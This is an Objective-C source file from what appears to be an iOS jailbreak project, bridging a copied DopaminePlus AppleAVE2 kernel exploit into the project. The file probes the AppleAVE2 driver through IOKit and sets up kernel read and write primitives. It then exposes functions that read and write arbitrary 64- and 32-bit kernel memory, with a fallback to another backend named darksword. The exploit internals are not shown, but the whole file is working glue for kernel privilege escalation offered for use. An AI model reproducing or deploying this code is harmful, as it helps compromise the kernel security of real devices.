//
//  dp_ave_bridge.m
//  ios-krw2 — DopaminePlus AVE backend bridge
//
//  Objective-C glue around the copied DopaminePlus AppleAVE2 exploit.
//  Sequence mirrors DopaminePlus AveExploitBackend.connect():
//    ave_exploit_set_log -> ave_exploit_init -> ave_exploit_probe
//    -> ave_exploit_setup_kread -> ave_exploit_setup_kwrite
//

#import <Foundation/Foundation.h>
#import <stdarg.h>
#import <stdio.h>
#import "dp_ave_bridge.h"
#import "ave_exploit.h"

// darksword's logging sink (LogTextView.h declares the same symbol).
extern void log_write(const char *msg);

static int g_dp_ave_active = 0;

static void dp_ave_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void dp_ave_log(const char *fmt, ...) {
    char b[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    log_write(b);
}

int dp_ave_run(void) {
    if (g_dp_ave_active) return 0;

    ave_exploit_set_log(^(NSString *line) {
        if (line.length) log_write(line.UTF8String);
    });

    ave_exploit_init();

    ave_exploit_result_t probe = {0};
    int probeRc = ave_exploit_probe(&probe);
    dp_ave_log("[dp-ave] probe rc=%d session=%d encode=%d kread=%d detail=%s",
               probeRc, probe.session_ok, probe.encode_ok, probe.kread_ready,
               probe.detail);

    // probeRc == 1 is the direct IOKit user client path; it only means the
    // kext is reachable. kread/kwrite readiness is decided by the setup stages.

    ave_exploit_result_t kr = {0};
    int krc = ave_exploit_setup_kread(&kr);
    dp_ave_log("[dp-ave] kread setup rc=%d ready=%d oob=%d detail=%s",
               krc, kr.kread_ready, kr.oob_read_bytes, kr.detail);

    ave_exploit_result_t kw = {0};
    int kwrc = ave_exploit_setup_kwrite(&kw);
    dp_ave_log("[dp-ave] kwrite setup rc=%d ready=%d detail=%s",
               kwrc, kw.kwrite_ready, kw.detail);

    int kready = ave_kread_is_ready();
    int wready = ave_kwrite_is_ready();

    if (kready) {
        g_dp_ave_active = 1;
        dp_ave_log("[dp-ave] selected as KRW backend (kread=1 kwrite=%d)", wready);
        return 0;
    }

    if (wready) {
        dp_ave_log("[dp-ave] kwrite-only primitive reported; kread not ready — "
                   "keeping darksword KRW backend");
    } else {
        dp_ave_log("[dp-ave] no primitive ready — keeping darksword KRW backend");
    }
    ave_exploit_destroy();
    return -1;
}

int dp_ave_active(void) {
    return g_dp_ave_active;
}

int dp_ave_kread_ready(void) {
    return g_dp_ave_active && ave_kread_is_ready();
}

int dp_ave_kwrite_ready(void) {
    return g_dp_ave_active && ave_kwrite_is_ready();
}

uint64_t dp_ave_kread64(uint64_t addr) {
    if (!dp_ave_kread_ready()) return 0;
    return ave_kread64(addr);
}

uint32_t dp_ave_kread32(uint64_t addr) {
    if (!dp_ave_kread_ready()) return 0;
    return ave_kread32(addr);
}

int dp_ave_kwrite64(uint64_t addr, uint64_t value) {
    if (!dp_ave_kwrite_ready()) return -1;
    return ave_kwrite64(addr, value);
}

int dp_ave_kwrite32(uint64_t addr, uint32_t value) {
    if (!dp_ave_kwrite_ready()) return -1;
    return ave_kwrite32(addr, value);
}

void dp_ave_teardown(void) {
    ave_exploit_destroy();
    g_dp_ave_active = 0;
}
